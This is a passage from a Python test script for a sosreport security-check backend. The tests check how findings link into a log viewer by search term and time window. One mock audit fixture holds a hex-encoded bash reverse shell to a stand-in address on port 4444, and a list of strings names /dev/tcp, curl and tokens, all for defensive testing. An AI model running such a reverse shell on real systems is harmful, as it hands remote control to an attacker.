          sc.name_term(it("deploy", kind="Account")) == "deploy" and sc.name_term(it("svc_backup-2.x", kind="Account")) == "svc_backup-2.x" and sc.name_term(it("web-01$", kind="Account")) == "web-01$" and sc.name_term(it("_chrony", kind="Account")) == "_chrony")
    free = [("root from 203.0.113.99", "Login"), ("203.0.113.9 and 198.51.100.4", "Address"), ("203.0.113.9, 198.51.100.4", "Address"), ("203.0.113.9:22", "Address"), ("203.0.113.0/24", "Address"), ("UID 1001", "Account"), ("?", "Account"),
            ("deploy, admin", "Account"), ("deploy admin", "Account"), ("Admin", "Account"), ("ab", "Account"), ("/usr/bin/cat", "Account"), ("9lives", "Account"), ("a$b", "Account"), ("x" * 40, "Account"), ("", "Account"),
            ("GID 1001", "Group"), ("Domain Users", "Group"), ("?", "Group"), ("sh", "Command"), ("bash", "Command"), ("agent.py", "Command"), ("example_hide", "Kernel module"), ("exec", "Rule key"), ("time-change", "Rule key"), ("httpd_t", "Domain"), ("/usr/bin/date", "Program"),
            ("ANOM_PROMISCUOUS", "Audit record"), ("setenforce 0", "Audit record"), ("an audit rule removed", "Audit record"), ("deploy", ""), ("deploy", "Login")]
    check("6. name_term: none for anything else - words around an address, two addresses, a port, a network, 'UID 1001', several names, a capital, two letters, a path, 'GID 1001', a name of another kind (a command, a module, a rule key, a domain, a record type): free text is never a filter",
          not [(n, k) for n, k in free if sc.name_term(it(n, kind=k))], [(n, k) for n, k in free if sc.name_term(it(n, kind=k))])
    q_of = lambda item: sorted({split(k["query"])[2] for k in cells(item)})   # noqa: E731
    check("6. open_logs: What's term first where both have one (an account that failed from an address: the address; an address that failed at a service: the service), Name's where What has none, none where neither has",
          q_of(it("svcuser", "40 failed authentications from 203.0.113.99", "Account")) == ["203.0.113.99"] and q_of(it("203.0.113.33", "40 failed logins to postfix", "postfix")) == ["postfix"]
          and q_of(it("svcuser", "3 records (the program sshd)", "Account")) == ["sshd"] and q_of(it("203.0.113.99", "240 failed logins", "Address")) == ["203.0.113.99"] and q_of(it("deploy", "33 failed logins from 9 addresses", "Account")) == ["deploy"]
          and q_of(it("deploy", "failed from 203.0.113.9 and 198.51.100.4", "Account")) == ["deploy"] and q_of(it("root from 203.0.113.99", "logged in (password) at Oct 12 03:05:02", "Login")) == [""]
          and "&q=" not in cells(it("several accounts", "33 failed logins", "Account"))[0]["query"], q_of(it("deploy", "33 failed logins from 9 addresses", "Account")))
    named = {cid: sorted({(i["kind"], i["name"], split(k["query"])[2]) for i in by_id[cid]["items"] for k in cells(i) if not sc.log_term(i["what"]) and "term" not in i}) for cid in with_logs}
    named = {cid: rows for cid, rows in named.items() if any(term for _k, _n, term in rows)}
    check("6. the mock, the checks filtered by Name: an address in L1, L12, W1, W2 and L14's web row; an account in L6, L10, L11 - each row's term is its Name, to the letter",
          sorted(named) == ["L1", "L10", "L11", "L12", "L14", "L6", "W1", "W2"] and all(term in ("", name) for rows in named.values() for _k, name, term in rows)
          and [t for _k, _n, t in named["L1"]] == ["198.51.100.23", "203.0.113.99"] and named["L11"] == [("Account", "deploy", "deploy")] and named["L10"] == [("Account", "apache", "apache")] and named["L12"] == [("Address", "198.51.100.150", "198.51.100.150")]
          and named["L14"] == [("web server", "203.0.113.34", "203.0.113.34")] and sorted(t for _k, _n, t in named["W1"]) == ["10.0.0.9", "198.51.100.61", "203.0.113.50"] and named["W2"] == [("Client", "203.0.113.50", "203.0.113.50")], named)
    check("6. L6: an account's rows are filtered by its name in the secure log and in the audit log (acct=\"toor\"), a group's rows by the group's name (grp=\"olduser\")",
          named["L6"] == [("Account", "backup", "backup"), ("Account", "olduser", "olduser"), ("Account", "toor", "toor"), ("Group", "backup", "backup"), ("Group", "olduser", "olduser")], named["L6"])
    check("6. name_term: a Name that is exactly one group's name is the term, by the rule of an account's (the kind is Group, one token)",
          sc.name_term(it("wheel", kind="Group")) == "wheel" and sc.name_term(it("backup", kind="Group")) == "backup" and q_of(it("backup", "group created at Oct 12 03:04:15", "Group")) == ["backup"])
    groups = []
    for i in by_id["L6"]["items"]:
        if i["kind"] != "Group":
            continue
        for k in cells(i):
            src, _e, term = split(k["query"])
            with open(paths[src[0]], errors="replace") as f:
                raw = f.read().splitlines()
            # the lines the row counts: the secure log's groupadd line of this group, the audit log's group records of this group (grp= first, else acct=)
            counted_lines = ([line for line in raw if re.search(r"groupadd\[\d+\]: new group: name=" + re.escape(i["name"]) + r"\b", line)] if src[0] == "secure"
                             else [line for line in raw if re.match(r"type=(?:ADD_GROUP|DEL_GROUP|GRP_MGMT) ", line) and re.search(r'\b(?:grp|acct)="?' + re.escape(i["name"]) + r'"?(?:\s|$|\')', line)])
            groups.append((i["name"], src[0], term, len(counted_lines), sum(1 for line in counted_lines if term in line), hits(planted, [paths[src[0]]], term, window(k["query"]))[0]))
    check("6. L6's group rows on the mock: in each log a row links to, the group's own lines are there (the groupadd line of the secure log, the group records of the audit log), every one of them holds the name, and the filtered view shows at least as many",
          sorted({(n, s_) for n, s_, *_x in groups}) == [("backup", "audit/audit.log"), ("backup", "secure"), ("olduser", "audit/audit.log")] and all(term == name and own > 0 and held == own and shown >= own for name, _s, term, own, held, shown in groups), groups)
    check("6. What's term stays where What has one, whatever Name is: A6 the address (Name the account svcuser), L14's services (Name the client's address), A2 and A5 the program, A7 and A8 the login uid",
          term_of("A6") == ["203.0.113.99"] and term_of("A2") == ["httpd"] and term_of("A7") == ["auid=990"] and term_of("A8") == ["auid=990"]
          and sorted({(i["kind"], split(k["query"])[2]) for i in by_id["L14"]["items"] for k in cells(i) if i["kind"] != "web server"}) == [("cockpit", "cockpit"), ("dovecot", "dovecot"), ("postfix", "postfix"), ("vsftpd", "vsftpd")])
    check("6. log_term: one address (IPv4 or IPv6) is the term, two are none; a time is no address; a login uid among other words is none (the event's other records lack it); a term with a comma is none",
          sc.log_term("12 failed authentications from 2001:db8::7") == "2001:db8::7" and sc.log_term("from 203.0.113.9 and 198.51.100.4") == "" and sc.log_term("logged in (password) at Oct 12 03:05:02") == ""
          and sc.log_term("15 requests, 12/Oct/2026:03:09:00 +0000 to 12/Oct/2026:03:09:53 +0000") == "" and sc.log_term("loaded once with insmod (finit_module), login uid 990 (svcuser)") == ""
          and sc.log_term("1,240 failed logins to dovecot") == "dovecot" and sc.log_term("") == "" and sc.log_term(None) == "" and sc.log_term("3 records (the program a,b)") == "")
    counted, by_name, empty = [], [], []
    for cid, i, ls in linked:
        m = re.match(r"^([\d,]+) (?:denials?|records?|failed authentications|failed logins|requests?)\b", i["what"])
        want = int(m.group(1).replace(",", "")) if m else 1
        if not sc.log_term(i["what"]):          # Name's term, or none: the lines of every log the row was read from, together
            found = [(split(k["query"])[0][0], split(k["query"])[2], window(k["query"])) for k in ls]
            if any(term for _s, term, _w in found) and "term" not in i:
                per = [(src, hits(planted, [paths[src]], term, win)[0]) for src, term, win in found]
                by_name.append((cid, i["name"], sum(n for _s, n in per), want))
                for src, n in per:
                    if not n:
                        with open(paths[src], errors="replace") as f:
                            empty.append((cid, src, i["name"] in f.read()))
            continue
        for k in ls:
            src, _e, term = split(k["query"])
            if cid != "L14":
                n, _all = hits(planted, [paths[src[0]]], term, window(k["query"]))
                counted.append((cid, term, n, want))
            else:           # a line of a service may stand for several failures ("3 attempts", "2 more authentication failures"): every failure line of the item's address holds the service
                with open(paths[src[0]], errors="replace") as f:
                    failures = [line for line in f if i["name"] in line and re.search(r"authentication failure|auth failed|authentication failed", line)]
                counted.append((cid, term, sum(1 for line in failures if term in line.lower()), len(failures) or 10 ** 9))
    check("6. a filter hides no line the item counts: in its file the term finds at least as many lines as What says (A2 10 denials, A5 10 records, A6 40 failures), and every failure line of a service's client names the service (L14)",
          len(counted) >= 9 and all(n >= want for _c, _t, n, want in counted), counted)
    check("6. Name's filter hides no line the row counts either, and its view is never empty: in the logs the row was read from the term finds at least as many lines as What says (L1 240 and 56 failed logins, L11 33, W1 15, 40 and 25 requests), "
          "at least one where What gives no number (L6, L10, L12, L14's web row, W2)",
          len(by_name) >= 15 and all(n >= want > 0 for _c, _n, n, want in by_name) and {c for c, *_x in by_name} == {"L1", "L6", "L10", "L11", "L12", "L14", "W1", "W2"}
          and dict((n, w) for c, n, _f, w in by_name if c == "L1") == {"203.0.113.99": 240, "198.51.100.23": 56} and [w for c, _n, _f, w in by_name if c == "L11"] == [33], by_name)
    check("6. no link of a Name filter opens an empty view: every one finds lines in its own file - the secure log, the audit log, and each access log of a client's row (it names only the logs the client was found in)",
          not empty, empty)
    check("6. the term goes into the query as text, URI-encoded (the viewer's search is plain text, not a pattern: nothing to escape but the URL)",
          split(sc.log_query(["audit/audit.log"], "auid=990"))[2] == "auid=990" and "q=auid%3D990" in sc.log_query(["audit/audit.log"], "auid=990") and sc.log_term("3 records (the program c++filt)") == "c++filt"
          and "q=c%2B%2Bfilt" in sc.log_query(["audit/audit.log"], "c++filt"))

    objects = sec_checks.parse(planted)[""]
    heads = {cid: [h["text"] for h in o["_detail"]["tables"][0]["head"]] for cid, o in objects.items() if o["_detail"]["tables"]}
    check("6. the detail: 'Read from' stays, a column 'Logs' follows it where a row has a log (L1, A11, W1); a check read from configuration or a command has no such column (S1, P1, T1, F5)",
          all(heads[c] == ["Kind", "Name", "What", "Read from", "Logs"] for c in ("L1", "A11", "W1", "L6", "L14")) and all(heads[c] == ["Kind", "Name", "What", "Read from"] for c in ("S1", "P1", "T1", "F5", "L4", "L13", "J1"))
          and sorted(c for c, h in heads.items() if "Logs" in h) == sorted(with_logs), {c: h for c, h in heads.items() if "Logs" in h and c not in with_logs})
    a15 = {r[3]: r[4] for r in objects["A15"]["_detail"]["tables"][0]["rows"]}
    check("6. in one table a row read from a log has the link and a row read from a command an empty cell (A15: the audit log, `auditctl -s`); 'Read from' is the text it was",
          a15["var/log/audit/audit.log"]["link"]["text"] == "Open logs" and a15["sos_commands/auditd/auditctl_-s"] == "" and objects["L1"]["_detail"]["tables"][0]["rows"][0][3] == "var/log/secure", a15)
    l6 = [r[4] for r in objects["L6"]["_detail"]["tables"][0]["rows"] if r[3] == "var/log/secure, var/log/audit/audit.log"]
    check("6. two logs are the shared list of two links", l6 and [k["link"]["aria"] for k in l6[0]["list"]] == ["Open logs: var/log/secure", "Open logs: var/log/audit/audit.log"], l6[:1])

    print("7. listed_name is the viewer's own listing")
    for label, tree, listing_of in (("the planted mock", planted, listing), ("the rotations", rot, lv.parse(rot))):
        base = sc.report_root(tree)
        named, files = {}, []
        for dirpath, _dirs, names in os.walk(base):
            for name in names:
                rel = os.path.relpath(os.path.join(dirpath, name), base)
                files.append(rel)
                if lv.listed_name(base, rel):
                    named[lv.listed_name(base, rel)] = rel
        want = {log["name"]: os.path.relpath(log["path"], base) for log in listing_of["available_logs"]}
        check(f"7. {label}: listed_name names exactly the files the viewer lists, each by the name the viewer gives it ({len(want)} of {len(files)} files)", named == want and len(want) >= 9, (sorted(set(named.items()) ^ set(want.items()))[:6]))
    check("7. the journal by its listed name; a compressed rotation, messages, a path outside the report, a missing file: no name",
          lv.listed_name(root, "sos_commands/logs/journalctl_--no-pager") == "journalctl (system)" and lv.listed_name(rot, "var/log/secure-20260928.gz") == "" and lv.listed_name(rot, "var/log/messages") == ""
          and lv.listed_name(rot, "var/log/secure.1") == "secure.1" and lv.listed_name(rot, "../planted/var/log/secure") == "" and lv.listed_name(rot, "var/log/nothing.log") == "" and lv.listed_name(rot, "") == "")
    out_link = os.path.join(rot, "var/log/linked.log")
    os.symlink(os.path.join(planted, "var/log/secure"), out_link)
    check("7. a link is not named (the viewer lists one that leads out of the report as unavailable)", lv.listed_name(rot, "var/log/linked.log") == "")
    os.remove(out_link)
    bare = os.path.join(WORK, "bare")
    shutil.copytree(planted, bare, symlinks=True)
    os.remove(os.path.join(bare, "var/log/secure"))
    l1 = [i for r in sec_logins.evaluate(bare) if r["id"] == "L1" for i in r["items"]][:1]
    k = links_of(sc.open_logs(l1[0], sc.report_root(bare))) if l1 else []
    check("7. a report without var/log/secure: L1 was read from the journal, and its link opens the journal ('journalctl (system)'), named 'Open logs: sos_commands/logs/journalctl_--no-pager'",
          l1 and l1[0]["where"].startswith("sos_commands/logs/journalctl_--no-pager") and k and split(k[0]["query"])[0] == ["journalctl (system)"] and k[0]["aria"] == "Open logs: sos_commands/logs/journalctl_--no-pager", (l1, k))
    check("7. without the report's root there is no link (nothing says the viewer lists the file)", sc.open_logs(by_id["L1"]["items"][0], None) == "" and "Logs" not in [h["text"] for h in sc.as_object(by_id["L1"])["_detail"]["tables"][0]["head"]])

    print("8. a row that states a time opens the log at that time")
    T = datetime(2026, 10, 12, 3, 18, 30)
    check("8. sc.at: the second of one time, or first through last (either order); the end is exclusive; no time, no window; the title names the last second, not the end",
          sc.at(T) == {"from": "2026-10-12T03:18:30", "to": "2026-10-12T03:18:31", "note": ""} and sc.at(T.replace(microsecond=250000))["from"] == "2026-10-12T03:18:30"
          and sc.at(T + timedelta(minutes=2), T)["from"] == "2026-10-12T03:18:30" and sc.at(T, T + timedelta(minutes=2))["to"] == "2026-10-12T03:20:31" and sc.at(None) is None
          and sc.at_text(sc.at(T)) == "the second 2026-10-12 03:18:30" and sc.at_text(sc.at(T, T + timedelta(seconds=59))) == "2026-10-12 03:18:30 to 03:19:29"
          and sc.at_text(sc.at(T, T + timedelta(days=1), note="the last of 3 runs")) == "2026-10-12 03:18:30 to 2026-10-13 03:18:30 (the last of 3 runs)")
    q = sc.log_query(["audit/audit.log"], "bash", sc.at(T))
    check("8. log_query: the window goes before the term, as the viewer reads a link (sources, from, to, q); log_link's title names the log, the term and the window",
          q == "sources=audit%2Faudit.log%2Celse%3Adefault&from=2026-10-12T03:18:30&to=2026-10-12T03:18:31&q=bash" and split(q) == (["audit/audit.log"], True, "bash") and window(q) == (T, T)
          and window(sc.log_query(["secure"], "x")) is None
          and sc.log_link("Open logs", ["secure"], "apache", "var/log/secure", window=sc.at(T))["link"]["title"] == "Log Collection > Log Viewer: var/log/secure, searched for apache, the second 2026-10-12 03:18:30", q)
    check("8. safe_term: plain words of the record's own fields, joined as any-of; a word with a space, a comma or a quote, one letter, or a long one is left out - a command line can never be a term",
          sc.safe_term("bash") == "bash" and sc.safe_term("example_hide", "insmod") == "example_hide,insmod" and sc.safe_term("/usr/bin/date", "TIME_") == "/usr/bin/date,TIME_" and sc.safe_term("sh") == "sh"
          and sc.safe_term("bash -c x") == "" and sc.safe_term("a,b") == "" and sc.safe_term('a"b', "?") == "" and sc.safe_term("x" * 81) == "" and sc.safe_term("a module the record does not name", "modprobe") == "modprobe"
          and sc.safe_term("", None) == "" and sc.safe_term("bash", "bash") == "bash")
    check("8. the clocks: an audit epoch as the viewer shows it (this machine's local time); an access log's time as written, its offset dropped, to the second or the minute; a syslog stamp with the year of the report's `date`",
          sc.audit_clock(1791774300) == datetime.fromtimestamp(1791774300) and sc.audit_clock(0) is None and sc.audit_clock("x") is None
          and sc.access_clock("12/Oct/2026:03:10:07 +0200") == datetime(2026, 10, 12, 3, 10, 7) and sc.access_clock("12/Oct/2026:03:10") == datetime(2026, 10, 12, 3, 10) and sc.access_clock("12/Oct/2026:03:10:07.123") == datetime(2026, 10, 12, 3, 10, 7)
          and sc.access_clock("yesterday") is None and sc.syslog_clock(sc.Report(planted))("Oct 12 03:05:02") == datetime(2026, 10, 12, 3, 5, 2) and sc.syslog_clock(sc.Report(planted))("not a time") is None
          and sc.syslog_clock(sc.Report(planted))("") is None)
    check("8. window_of: an item's own window, or - for an item of two logs with two clocks - the audit log's for the audit log and the other for the rest; item() keeps at and term only when given",
          sc.window_of({"at": sc.at(T)}, "var/log/secure") == sc.at(T) and sc.window_of({"at": {"log": sc.at(T), "audit": None}}, "var/log/audit/audit.log") is None
          and sc.window_of({"at": {"log": sc.at(T), "audit": sc.at(T, T + timedelta(seconds=5))}}, "var/log/audit/audit.log.1")["to"] == "2026-10-12T03:18:36"
          and sc.window_of({"at": {"log": sc.at(T), "audit": None}}, "var/log/secure-20261005") == sc.at(T) and sc.window_of({}, "var/log/secure") is None
          and "at" not in sc.item("x") and "term" not in sc.item("x") and sc.item("x", term="")["term"] == "" and sc.item("x", at=sc.at(T))["at"]["from"] == "2026-10-12T03:18:30")

    # A11, the reported row: bash through /dev/tcp
    ep = mock_sos_security.AUDIT_EPOCH
    a11 = {(i["name"], i["kind"], i["what"].split(";")[0]): i for i in by_id["A11"]["items"]}
    bash = a11[("bash", "Command", "opens a network connection through /dev/tcp")]
    k = cells(bash)
    local = datetime.fromtimestamp(ep + 810)
    check("8. A11's bash row: one link, to the audit log, the window the event's second on the viewer's clock (the epoch as this machine's local time - not the UTC the row's words say), searched for the program",
          len(k) == 1 and split(k[0]["query"]) == (["audit/audit.log"], True, "bash") and window(k[0]["query"]) == (local, local) and "2026-10-12 03:18:30 UTC" in bash["what"]
          and k[0]["title"] == f"Log Collection > Log Viewer: var/log/audit/audit.log, searched for bash, the second {local:%Y-%m-%d %H:%M:%S} (audit times as the Log Viewer shows them: this machine's local time)", (k, bash["what"]))
    audit_file = [paths["audit/audit.log"]]
    in_window = lv.parse_date_range(planted, local.isoformat(), local.isoformat(), audit_file, limit=1000000)["log_entries"]
    kinds_in = sorted(e["message"].split("]")[0][1:] for e in in_window)
    check("8. ... the window holds the event's records and nothing else of the log (SYSCALL and its two EXECVE records, of 100s of lines; the commands 10 seconds before and after are outside), and the term finds the event there",
          kinds_in == ["EXECVE", "EXECVE", "SYSCALL"] and all(e["timestamp_obj"][:19] == local.isoformat() for e in in_window) and hits(planted, audit_file, "bash", window(k[0]["query"]))[0] == 2
          and hits(planted, audit_file, "")[1] > 100, (kinds_in, hits(planted, audit_file, "")[1]))
    secrets = (mock_sos_security.PLANTED_SECRET, mock_sos_security.C2, "/dev/tcp", "base64", "curl", "--token", "x.sh", "4444")
    a11_links = [k for i in by_id["A11"]["items"] for k in cells(i)]
    check("8. no link of A11 holds a command line or an argument - the query and the title name the program, the window and the file only (the planted secret, the peer's address, /dev/tcp, an option: none of them)",
          len(a11_links) == 4 and not [(w, k["query"]) for k in a11_links for w in secrets if w in unquote(k["query"]) or w in k["title"] or w in k["aria"]]
          and sorted(split(k["query"])[2] for k in a11_links) == ["agent.py", "bash", "sh", "sh"], [(unquote(k["query"]), k["title"]) for k in a11_links])
    every_link = [(cid, i, k) for cid, i, ls in linked for k in ls]
    check("8. no link of any check holds the planted secret",
          not [(cid, k["query"]) for cid, _i, k in every_link if mock_sos_security.PLANTED_SECRET in unquote(k["query"]) + k["title"]])
    timed = sorted({cid for cid, _i, k in every_link if window(k["query"])}, key=lambda c: (c[0], int(c[1:])))
    check("8. the checks whose rows state a time open the log at it: A7, A8, A9, A11, A12, A13, A15, L2, L3, L6, L10, L14 (its web row), W1, W2; the rows that are a count over the whole log keep the search alone (A2, A5, A6, A14, L1, L9, L11, L12, L14's services)",
          timed == ["A7", "A8", "A9", "A11", "A12", "A13", "A15", "L2", "L3", "L6", "L10", "L14", "W1", "W2"]
          and not [cid for cid, i, k in every_link if cid in ("A2", "A5", "A6", "A14", "L1", "L9", "L11", "L12") and window(k["query"])]
          and [i["kind"] for cid, i, k in every_link if cid == "L14" and window(k["query"])] == ["web server"], timed)
    landed = [(cid, i["name"], split(k["query"])[0][0], split(k["query"])[2]) + hits(planted, [paths[split(k["query"])[0][0]]], split(k["query"])[2], window(k["query"])) for cid, i, k in every_link if window(k["query"])]
    whole = {src: hits(planted, [paths[src]], "")[1] for src in {x[2] for x in landed}}
    check("8. every such link lands: its window with its term shows rows (never an empty view), and the window alone is a small part of its log (at most a tenth of the lines: the event's surroundings, not the log)",
          len(landed) >= 30 and all(n > 0 and 0 < total <= max(3, whole[src] // 10) for _c, _n, src, _t, n, total in landed if _c not in ("W1", "W2", "L14", "A9"))
          and all(n > 0 and total < whole[src] for _c, _n, src, _t, n, total in landed), [(x, whole[x[2]]) for x in landed if not x[4] or x[5] >= whole[x[2]]])
    want_rows = {"A12": [("example_hide", "example_hide,insmod", 2), ("br_netfilter", "br_netfilter,modprobe", 2)], "A13": [("/usr/bin/date", "/usr/bin/date,TIME_", 2)], "A15": [("DAEMON_END", "DAEMON_END", 1), ("DAEMON_ABORT", "DAEMON_ABORT", 1)]}
    got_rows = {cid: [(name, term, n) for c, name, _s, term, n, _t in landed if c == cid] for cid in want_rows}
    check("8. the terms are fields of the records: A12 the module or the program that loaded it (KERN_MODULE and SYSCALL of the event), A13 the program or a TIME_ record, A15 the record type - each finds its event's records in the window, to the row",
          got_rows == want_rows, got_rows)
    l2 = [(i["name"], split(k["query"])[2], window(k["query"])[0], hits(planted, [paths["secure"]], split(k["query"])[2], window(k["query"]))) for cid, i, k in every_link if cid in ("L2", "L3")]
    check("8. L2 and L3 (Name 'root from <address>'): the secure log at the second of the login as the line writes it (03:05:02, no zone), searched for the address - the Accepted line is there",
          ("root from 203.0.113.99", "203.0.113.99", datetime(2026, 10, 12, 3, 5, 2)) in [x[:3] for x in l2] and all(n >= 1 and total <= 5 for *_x, (n, total) in l2) and len(l2) == 3, l2)
    toor = [(k["aria"], window(k["query"])) for i in by_id["L6"]["items"] if i["name"] == "toor" for k in cells(i)]
    check("8. L6, a row of two logs: each link has its own log's time - the secure log the line's (03:04:09), the audit log its records' on the viewer's clock (the epoch as local time)",
          toor == [("Open logs: var/log/secure", (datetime(2026, 10, 12, 3, 4, 9),) * 2), ("Open logs: var/log/audit/audit.log", (datetime.fromtimestamp(ep - 51),) * 2)], toor)
    w = {(cid, i["name"]): window(k["query"]) for cid, i, k in every_link if cid in ("W1", "W2")}
    check("8. W1 from the client's first request through its last, W2 and L14's web row from the first minute of the burst through the whole last minute; a row read from an HAProxy log has no window (the viewer lists it by syslog's time, not the request's)",
          w[("W1", "203.0.113.50")] == (datetime(2026, 10, 12, 3, 9, 0), datetime(2026, 10, 12, 3, 9, 53)) and w[("W2", "203.0.113.50")] == (datetime(2026, 10, 12, 3, 11, 0), datetime(2026, 10, 12, 3, 12, 59))
          and sec_web.row_window({"first": "12/Oct/2026:03:10", "last": "12/Oct/2026:03:10", "files": ["var/log/haproxy.log"]}, ["var/log/haproxy.log"], ["var/log/haproxy.log"], minutes=True) is None
          and sec_web.row_window({"first": "12/Oct/2026:03:10", "last": "12/Oct/2026:03:10", "files": ["a"]}, ["a"], [], minutes=True) == sc.at(datetime(2026, 10, 12, 3, 10), datetime(2026, 10, 12, 3, 10, 59))
          and sec_web.row_window({"first": "?", "last": "?", "files": ["a"]}, ["a"], []) is None, w)

    # several runs over a rotation: the last run, in the file that holds it
    runs = os.path.join(WORK, "runs")
    ev = lambda epoch, serial, exe="/usr/bin/bash": [   # noqa: E731
        f'type=SYSCALL msg=audit({epoch}.100:{serial}): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=4 items=2 ppid=1 pid={serial} auid=4294967295 uid=48 gid=48 euid=48 suid=48 fsuid=48 egid=48 sgid=48 fsgid=48 tty=(none) ses=4294967295 comm="bash" exe="{exe}" key="exec"',
        f'type=EXECVE msg=audit({epoch}.100:{serial}): argc=3 a0="bash" a1="-c" a2={"bash -i >& /dev/tcp/203.0.113.66/4444 0>&1".encode().hex().upper()}']
    quiet_line = lambda epoch, serial: f'type=SYSCALL msg=audit({epoch}.100:{serial}): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=4 items=2 ppid=1 pid={serial} auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 egid=1000 sgid=1000 fsgid=1000 tty=pts0 ses=3 comm="ls" exe="/usr/bin/ls" key="exec"'   # noqa: E731
    for rel, body in (("version.txt", "sosreport: 4.7.0\n"), ("sos_commands/date/date", "Mon Oct 12 14:00:00 UTC 2026\n"),
                      ("var/log/audit/audit.log.1", "\n".join(ev(ep - 5000, 501) + [quiet_line(ep - 4999, 502)] + ev(ep - 4000, 503)) + "\n"),
                      ("var/log/audit/audit.log", "\n".join([quiet_line(ep - 100, 601)] + ev(ep, 602) + [quiet_line(ep, 603), quiet_line(ep + 1, 604), quiet_line(ep + 60, 605)]) + "\n")):
        os.makedirs(os.path.dirname(os.path.join(runs, rel)), exist_ok=True)
        with open(os.path.join(runs, rel), "w") as f:
            f.write(body)
    runs_paths = {log["name"]: log["path"] for log in lv.parse(runs)["available_logs"]}
    row = [i for r in sec_selinux.evaluate(runs) if r["id"] == "A11" for i in r["items"]]
    rk = links_of(sc.open_logs(row[0], sc.report_root(runs))) if row else []
    last = datetime.fromtimestamp(ep)
    shown = lv.parse_date_range(runs, last.isoformat(), last.isoformat(), [runs_paths["audit/audit.log"]], limit=1000)["log_entries"] if rk else []
    check("8. a row of several runs (run 3 times, over audit.log.1 and audit.log): one link, to the file of the last run, at the last run's second - the title says 'the last of 3 runs'; Read from still names both files",
          len(row) == 1 and "run 3 times" in row[0]["what"] and row[0]["where"] == "var/log/audit/audit.log.1, var/log/audit/audit.log" and len(rk) == 1 and split(rk[0]["query"]) == (["audit/audit.log"], True, "bash")
          and window(rk[0]["query"]) == (last, last) and "(the last of 3 runs; audit times as the Log Viewer shows them: this machine's local time)" in rk[0]["title"] and rk[0]["aria"] == "Open logs: var/log/audit/audit.log", (row, rk))
    check("8. ... the window shows the last run's two records and the one other record of that second - not the run a second later, not the earlier runs; the term keeps the run's two",
          sorted(e["pid"] for e in shown) == ["", "602", "603"] and hits(runs, [runs_paths["audit/audit.log"]], "bash", (last, last))[0] == 2, [(e["pid"], e["message"][:20]) for e in shown])

    # the zone of the machine the backend runs on: the window moves with the viewer's clock, the event stays in it
    probe = (
        "import os, sys, json, time\n"
        "sys.path.insert(0, sys.argv[1])\n"
        "from datetime import datetime, timedelta\n"
        "from urllib.parse import unquote\n"
        "import re, io, contextlib\n"
        "from parsers.sosreport import _seccheck as sc, log_viewer as lv, sec_selinux\n"
        "with contextlib.redirect_stdout(io.StringIO()):\n"
        "    row = [i for r in sec_selinux.evaluate(sys.argv[2]) if r['id'] == 'A11' for i in r['items']][0]\n"
        "    cell = sc.open_logs(row, sc.report_root(sys.argv[2]))\n"
        "    q = unquote(cell['link']['query'])\n"
        "    a, b = re.search(r'&from=([^&]*)&to=([^&]*)', q).groups()\n"
        "    end = (datetime.fromisoformat(b) - timedelta(seconds=1)).isoformat()\n"
        "    path = [l['path'] for l in lv.parse(sys.argv[2])['available_logs'] if l['name'] == 'audit/audit.log']\n"
        "    rows = lv.parse_date_range(sys.argv[2], a, end, path, limit=1000)['log_entries']\n"
        "print(json.dumps({'from': a, 'what': row['what'], 'rows': sorted(e['pid'] for e in rows), 'shown': sorted({e['timestamp_obj'][:19] for e in rows})}))\n")
    zones = {}
    for zone in ("UTC", "Asia/Tokyo", "America/New_York"):
        out = subprocess.run([sys.executable, "-c", probe, os.path.join(REPO, "backend"), runs], env=dict(os.environ, TZ=zone), capture_output=True, text=True, timeout=120)
        zones[zone] = json.loads(out.stdout.strip().splitlines()[-1]) if out.returncode == 0 and out.stdout.strip() else {"error": out.stderr[-600:]}
    utc = datetime.fromtimestamp(ep, timezone.utc).replace(tzinfo=None)
    want_from = {"UTC": utc, "Asia/Tokyo": utc + timedelta(hours=9), "America/New_York": utc - timedelta(hours=4)}
    check("8. with the backend in UTC, in Tokyo (+9) and in New York (-4): the row's words say the same UTC time, the window is that instant on the viewer's clock of that machine, the Timestamp column shows the window's second, and the event's rows are in it - a UTC time on the finding never shifts the window",
          all("error" not in z for z in zones.values()) and all(z["from"] == want_from[name].isoformat() and z["shown"] == [z["from"]] and z["rows"] == ["", "602", "603"] and f"{utc:%Y-%m-%d %H:%M:%S} UTC" in z["what"] for name, z in zones.items())
          and len({z["from"] for z in zones.values()}) == 3, zones)
finally:
    shutil.rmtree(WORK, ignore_errors=True)

failed_checks = [label for label, ok in results if not ok]
print(f"\n{len(results) - len(failed_checks)}/{len(results)} checks passed")
sys.exit(1 if failed_checks else 0)
